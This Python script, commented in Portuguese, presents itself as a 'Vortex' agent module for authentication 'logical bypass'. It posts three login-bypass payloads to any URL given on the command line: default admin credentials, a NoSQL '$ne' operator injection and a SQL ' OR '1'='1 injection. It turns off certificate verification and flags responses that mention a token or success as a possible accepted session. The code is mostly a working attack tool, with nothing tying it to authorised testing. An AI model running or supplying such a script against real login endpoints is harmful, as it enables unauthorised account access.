#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Vortex Architecture v4.1 - Agente AVP (Analisador de Vetores Preditivos)
Módulo: Análise de Estrutura de Resposta & Bypass Lógico
Caminho Oficial: $PREFIX/opt/sistema_comercial/avp_analyzer.py
"""

import sys
import json
import urllib.request
import urllib.error
import ssl

def print_header():
    print("=" * 60)
    print(" 🟢 VORTEX v4.1 | AGENTE AVP - MÓDULO DE LÓGICA DE AUTENTICAÇÃO")
    print(" Caminho: $PREFIX/opt/sistema_comercial/avp_analyzer.py")
    print("=" * 60)

def test_auth_logic(target_url):
    print(f"\n[+] Auditando comportamento de resposta em: {target_url}\n")
    
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    # Payloads lógicos conceituais para checagem de parse (JSON / Form)
    payloads = [
        {"desc": "Payload Padrão (String)", "data": {"username": "admin", "password": "password"}},
        {"desc": "Estrutura NoSQL ($ne Operator)", "data": {"username": {"$ne": None}, "password": {"$ne": None}}},
        {"desc": "Injeção Lógica Booleana", "data": {"username": "' OR '1'='1", "password": "' OR '1'='1"}}
    ]

    for p in payloads:
        print(f"[*] Testando: {p['desc']}")
        json_bytes = json.dumps(p["data"]).encode('utf-8')
        
        req = urllib.request.Request(
            target_url,
            data=json_bytes,
            headers={
                'Content-Type': 'application/json',
                'User-Agent': 'Vortex-AVP-Agent/4.1'
            },
            method='POST'
        )

        try:
            with urllib.request.urlopen(req, context=ctx, timeout=5) as response:
                body = response.read().decode('utf-8', errors='ignore')
                print(f"  [✓] HTTP {response.getcode()} | Tamanho: {len(body)} bytes")
                if "token" in body.lower() or "success" in body.lower():
                    print("  [!] RESPOSTA INDICA POSSÍVEL ACEITAÇÃO DE SESSÃO!")
        except urllib.error.HTTPError as e:
            print(f"  [!] HTTP Error: {e.code} (Tratamento de erro no backend)")
        except urllib.error.URLError as e:
            print(f"  [ERRO] Falha de conexão: {e.reason}")
        print("-" * 50)

if __name__ == "__main__":
    print_header()
    if len(sys.argv) < 2:
        print("\nUso: python avp_analyzer.py <URL_ENDPOINT_LOGIN>")
    else:
        test_auth_logic(sys.argv[1])
